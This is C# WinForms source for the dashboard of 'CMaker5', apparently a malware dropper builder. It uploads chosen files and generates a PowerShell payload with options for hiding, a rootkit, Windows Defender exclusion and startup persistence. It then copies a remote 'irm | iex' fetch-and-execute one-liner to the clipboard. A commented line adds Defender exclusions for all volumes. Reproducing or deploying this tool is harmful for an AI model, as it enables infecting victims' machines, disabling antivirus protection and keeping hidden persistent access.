using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Data;
using System.Drawing;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Windows.Forms;
using CMaker5.Config;
using CMaker5.Core;
using System.IO;

namespace CMaker5.UI
{
    public partial class Dashboard : Forms
    {
        private static List<string> path = new List<string>();
        
        public Dashboard()
        {
            InitializeComponent();
        }
        private enum Outputs
        {
            Code,
            Batch_File
        }
        private async void startBut_Click(object sender, EventArgs e)
        {
            //string _TYPE = "";
            bool _HIDE = HIDDENSwitch.Checked;
            bool _ROOTKIT = ROOTKITSwitch.Checked;
            bool _WDEX = WDEXSwitch.Checked;
            bool _STARTUP = STARTUPSwitch.Checked;
            string _DROP_PATH = dropPathCombo.Text;

            List<string> links = new List<string>();
            List<string> exts = new List<string>();
            try
            {
                this.addFilesBut.Hide();
                this.startBut.Hide();
                this.loadingProg.Show();
                //this.loadingProg

                foreach (var link in path)
                {
                    string _cLink = await FileUploader.UploadFileAsync(link);
                    if (!string.IsNullOrWhiteSpace(_cLink))
                    {
                        links.Add(_cLink);
                        exts.Add(Path.GetExtension(link));
                        //    string _DATA = $"@echo off \n PowerShell - WindowStyle Hidden - Command \"\" \n for / f %% A in ('mountvol ^| find \":\"') do (> nul powershell - c add - mppreference - exclusionpath %% A)\n{code}\ndel $~dp0";
                    }
                }
                System.Diagnostics.Debug.WriteLine(links);
                if (links.Count >= 0)
                {
                    Powershell ps = new Powershell(links, exts, _WDEX, _HIDE, _ROOTKIT, _STARTUP, _DROP_PATH);
                    string code = ps.ToPowershell();
                    string _finalCode = await FileUploader.UploadTextAsync(code);
                    if (!string.IsNullOrWhiteSpace(_finalCode))
                    {
                        MessageBox.Show($"Code is copied!\npowershell \"irm {_finalCode} | iex\"", "CMaker", MessageBoxButtons.OK, MessageBoxIcon.Information);
                        Clipboard.SetText($"powershell \"irm {_finalCode} | iex\"");
                    }

                }

            }
            finally 
            {
                this.loadingProg.Hide();
                this.addFilesBut.Show();
                this.startBut.Show();
            }
        }

        private void addFilesBut_Click(object sender, EventArgs e)
        {
            OpenFileDialog fDialog = new OpenFileDialog();
            fDialog.Multiselect = true;
            fDialog.Title = "Select one file or more";
            if (fDialog.ShowDialog() == DialogResult.OK)
            {
                addFilesBut.Enabled = false;
                STARTUPSwitch.Enabled = false;
                Cursor = Cursors.WaitCursor;
                try
                {
                    string[] files_path = fDialog.FileNames;

                    foreach (string path2 in files_path)
                    {
                        path.Add(path2);

                    }

                }
                finally
                {
                    addFilesBut.Enabled = true;
                    STARTUPSwitch.Enabled = true;
                    Cursor = Cursors.Default;
                }
            }
        }

        private void guna2Button4_Click(object sender, EventArgs e)
        {
            System.Diagnostics.Process.Start("https://discord.gg/pEu235WRfy");
        }

        private void guna2Button2_Click(object sender, EventArgs e)
        {
            System.Diagnostics.Process.Start("https://github.com/redpwnx");

        }


        private void guna2Button1_Click(object sender, EventArgs e)
        {
            Application.Exit();
        }

        private void guna2HtmlLabel1_Click(object sender, EventArgs e)
        {

        }

        private void guna2Button3_Click_1(object sender, EventArgs e)
        {
            System.Diagnostics.Process.Start("https://t.me/redpwnx");
        }
    }
}
